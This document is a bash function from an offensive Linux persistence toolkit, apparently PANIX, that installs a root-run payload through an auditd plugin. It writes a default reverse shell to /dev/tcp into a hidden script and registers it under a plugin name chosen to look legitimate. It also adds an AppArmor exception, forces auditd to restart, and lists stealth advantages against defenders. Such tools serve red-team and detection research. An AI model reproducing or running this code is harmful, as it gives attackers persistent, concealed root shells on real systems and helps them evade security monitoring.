setup_audit() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# auditd plugin persistence.
	#
	# Abuses the Linux audit daemon's plugin architecture to pipe audit
	# events to an external program. The audit dispatcher (audispd, or
	# auditd >= 3.0 built-in) reads plugin configuration files from
	# /etc/audit/plugins.d/ (modern) or /etc/audisp/plugins.d/ (legacy)
	# and spawns the configured programs, feeding them audit event lines
	# on stdin.
	#
	# This is conceptually similar to rsyslog omprog but operates at
	# a different layer: the kernel audit subsystem. Triggers include:
	#   - Any process execution (execve syscall)
	#   - File access/modification
	#   - Network connections
	#   - User authentication events (PAM, login)
	#   - Basically any auditable kernel event
	#
	# The plugin fires whenever auditd dispatches events, which on most
	# systems is continuous. Rate-limiting is built into the payload.
	#
	# Key advantage: audit plugins are rarely inspected by defenders.
	# The focus is typically on audit rules and log integrity, not on
	# what external programs are receiving the event stream.
	#
	# Root only: audit configuration is root-owned.
	#
	# Cross-distro: auditd is available on all major enterprise Linux
	# distributions (RHEL, CentOS, Ubuntu, Debian, SUSE, Fedora).
	# However, it is NOT always installed/running by default on desktop
	# systems — hence we check for an active audit subsystem first.
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_audit() {
		echo "Usage: ./panix.sh --audit [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --audit --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --audit --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_audit
				exit 0
				;;
			* )
				echo "Invalid option for --audit: $1"
				echo "Try './panix.sh --audit --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Root check
	# ================================================================

	if ! check_root; then
		echo "[-] Error: This technique requires root privileges."
		echo "    Audit configuration is owned by root."
		exit 1
	fi

	# ================================================================
	# Step 1: Check if auditd is installed and active
	# ================================================================
	#
	# The user explicitly wants: if audit subsystem is not in use, exit.
	# We check for the auditd binary AND that it's actually running.

	if ! command -v auditd &>/dev/null && ! command -v auditctl &>/dev/null; then
		echo "[-] Error: auditd is not installed."
		echo "    This module requires the Linux audit framework."
		echo "    Install with:"
		echo "      Debian/Ubuntu: sudo apt install auditd"
		echo "      RHEL/CentOS:   sudo yum install audit"
		echo "      Fedora:        sudo dnf install audit"
		exit 1
	fi

	# Check if auditd is actively running
	local auditd_running=0

	if systemctl is-active auditd &>/dev/null 2>&1; then
		auditd_running=1
	elif pidof auditd &>/dev/null 2>&1; then
		auditd_running=1
	fi

	if [[ $auditd_running -eq 0 ]]; then
		echo "[-] Error: auditd is not running on this system."
		echo "    The audit subsystem must be active for this module to work."
		echo "    Start with: sudo systemctl start auditd"
		echo "    Enable on boot: sudo systemctl enable auditd"
		exit 1
	fi

	echo "[+] Audit subsystem is active."

	# ================================================================
	# Step 2: Locate the plugin directory
	# ================================================================
	#
	# audit >= 3.0: plugins moved from /etc/audisp/plugins.d/ into
	#               /etc/audit/plugins.d/ (audispd merged into auditd)
	# audit <  3.0: plugins live in /etc/audisp/plugins.d/
	#
	# We check both, preferring the modern path.

	local plugin_dir=""

	if [[ -d "/etc/audit/plugins.d" ]]; then
		plugin_dir="/etc/audit/plugins.d"
		echo "[*] Plugin directory (modern): $plugin_dir"
	elif [[ -d "/etc/audisp/plugins.d" ]]; then
		plugin_dir="/etc/audisp/plugins.d"
		echo "[*] Plugin directory (legacy): $plugin_dir"
	else
		# Try to create the modern path
		if mkdir -p "/etc/audit/plugins.d" 2>/dev/null; then
			plugin_dir="/etc/audit/plugins.d"
			echo "[*] Created plugin directory: $plugin_dir"
		else
			echo "[-] Error: No audit plugin directory found."
			echo "    Expected: /etc/audit/plugins.d/ or /etc/audisp/plugins.d/"
			exit 1
		fi
	fi

	# ================================================================
	# Validate arguments
	# ================================================================

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --audit --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --audit --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "[-] Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --audit --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --audit --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 3: Create the payload script
	# ================================================================
	#
	# The audit dispatcher pipes audit event lines to the program's
	# stdin. Our script reads them in a loop (to keep the pipe alive)
	# and triggers the payload with a rate-limit cooldown.
	#
	# The script runs as root (same as auditd).

	local payload_dir="/usr/local/lib/.panix"
	local payload_script="${payload_dir}/.audit-plugin"

	mkdir -p "$payload_dir"

	cat > "$payload_script" << 'PAYLOAD_HEADER'
#!/bin/bash
# Audit event processing helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

COOLDOWN=30
LOCKFILE="/tmp/.panix-audit.lock"

while IFS= read -r line; do
    # Rate-limit: skip if triggered within COOLDOWN seconds
    if [ -f "$LOCKFILE" ]; then
        last=$(stat -c %Y "$LOCKFILE" 2>/dev/null || echo 0)
        now=$(date +%s)
        elapsed=$((now - last))
        if [ "$elapsed" -lt "$COOLDOWN" ]; then
            continue
        fi
    fi
    touch "$LOCKFILE"

    # Execute payload
PAYLOAD_HEADER

	# Append the actual payload line (variable-expanded)
	echo "    ${payload} # PANIX" >> "$payload_script"

	cat >> "$payload_script" << 'PAYLOAD_FOOTER'
done
PAYLOAD_FOOTER

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# ================================================================
	# Step 4: Create the audit plugin configuration
	# ================================================================
	#
	# Plugin config format (man audispd):
	#   active = yes        — enable the plugin
	#   direction = out     — events flow from auditd to the plugin
	#   path = /path/prog   — the external program to run
	#   type = always       — always dispatch events (vs "builtin")
	#   args =              — optional command-line arguments
	#   format = string     — send events as text (vs binary)
	#
	# The plugin name is chosen to blend with legitimate audit tools.

	local plugin_conf="${plugin_dir}/panix-af_unix.conf"

	cat > "$plugin_conf" << PLUGIN_EOF
# GID-based event routing for af_unix audit channel
# Provides supplementary event processing for local audit consumers
active = yes
direction = out
path = ${payload_script}
type = always
format = string
PLUGIN_EOF

	chmod 0640 "$plugin_conf"
	echo "[+] Created plugin config: $plugin_conf"

	# ================================================================
	# Step 5: Handle AppArmor (if active for auditd)
	# ================================================================

	local apparmor_profile="/etc/apparmor.d/usr.sbin.auditd"
	local apparmor_local="/etc/apparmor.d/local/usr.sbin.auditd"

	if [[ -f "$apparmor_profile" ]] && command -v apparmor_parser &>/dev/null; then
		echo "[*] AppArmor profile detected for auditd."

		# Ensure the local override directory/file exists
		mkdir -p "$(dirname "$apparmor_local")" 2>/dev/null

		if ! grep -q "$payload_script" "$apparmor_local" 2>/dev/null; then
			echo "  ${payload_script} Ux, # PANIX" >> "$apparmor_local"
			echo "[+] Added AppArmor exception: $apparmor_local"
		else
			echo "[*] AppArmor exception already present."
		fi

		# Reload the profile
		if apparmor_parser -r "$apparmor_profile" 2>/dev/null; then
			echo "[+] AppArmor profile reloaded."
		else
			echo "[!] Warning: Failed to reload AppArmor profile."
			echo "[!] Reload manually: sudo apparmor_parser -r $apparmor_profile"
		fi
	fi

	# ================================================================
	# Step 6: Restart auditd to pick up the new plugin
	# ================================================================
	#
	# auditd is special: systemctl restart may fail because auditd
	# is configured with RefuseManualStop=yes on many distros.
	# We try multiple methods:
	#   1. service auditd restart (bypasses systemd restrictions)
	#   2. kill -HUP (signal auditd to reload config)
	#   3. systemctl restart as last resort

	echo "[*] Restarting auditd to load plugin..."

	local restart_ok=0

	# Method 1: service command (often works even when systemctl doesn't)
	if service auditd restart &>/dev/null 2>&1; then
		restart_ok=1
		echo "[+] auditd restarted via service command."
	fi

	# Method 2: SIGHUP to reload configuration
	if [[ $restart_ok -eq 0 ]]; then
		local auditd_pid
		auditd_pid=$(pidof auditd 2>/dev/null)
		if [[ -n "$auditd_pid" ]]; then
			kill -HUP "$auditd_pid" 2>/dev/null
			sleep 1
			if pidof auditd &>/dev/null; then
				restart_ok=1
				echo "[+] Sent SIGHUP to auditd (pid $auditd_pid) to reload config."
				echo "[!] Note: SIGHUP may not load NEW plugins on all versions."
				echo "[!] If the plugin doesn't fire, a full restart may be needed:"
				echo "[!]   sudo service auditd restart"
			fi
		fi
	fi

	# Method 3: systemctl
	if [[ $restart_ok -eq 0 ]]; then
		if systemctl restart auditd &>/dev/null 2>&1; then
			restart_ok=1
			echo "[+] auditd restarted via systemctl."
		fi
	fi

	if [[ $restart_ok -eq 0 ]]; then
		echo "[!] Warning: Could not restart auditd."
		echo "[!] The plugin will load on next auditd restart or reboot."
		echo "[!] Try manually: sudo service auditd restart"
	fi

	# Verify auditd is still running after restart
	sleep 1
	if pidof auditd &>/dev/null; then
		echo "[+] auditd is running."
	else
		echo "[!] Warning: auditd is not running after restart attempt."
		echo "[!] Check: sudo systemctl status auditd"
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] auditd plugin persistence established!"
	echo "[*] Plugin config:   $plugin_conf"
	echo "[*] Payload script:  $payload_script"
	echo ""
	echo "[*] The payload fires whenever auditd dispatches audit events."
	echo "[*] On a typical system this includes:"
	echo "    - Process execution (execve) — every command run"
	echo "    - User authentication (login, sudo, su, SSH)"
	echo "    - File access/modification (if audit rules are defined)"
	echo "    - System calls matching configured audit rules"
	echo "    - Service start/stop events"
	echo ""
	echo "[*] Rate-limited to once per 30 seconds to prevent rapid re-triggering."
	echo "[*] Survives reboots: auditd loads plugins from $plugin_dir on start."
	echo ""
	echo "[*] Stealth considerations:"
	echo "    - Audit plugin configs are rarely inspected by defenders."
	echo "    - Focus is typically on audit rules and log integrity."
	echo "    - Plugin runs as root under auditd's process tree."
	echo "    - Different trigger vector from rsyslog/systemd-based persistence."
	echo ""
	echo "[*] To verify plugin is loaded:"
	echo "    sudo service auditd status"
	echo "    ls -la $plugin_conf"
	echo "    ps aux | grep audit-plugin"
}
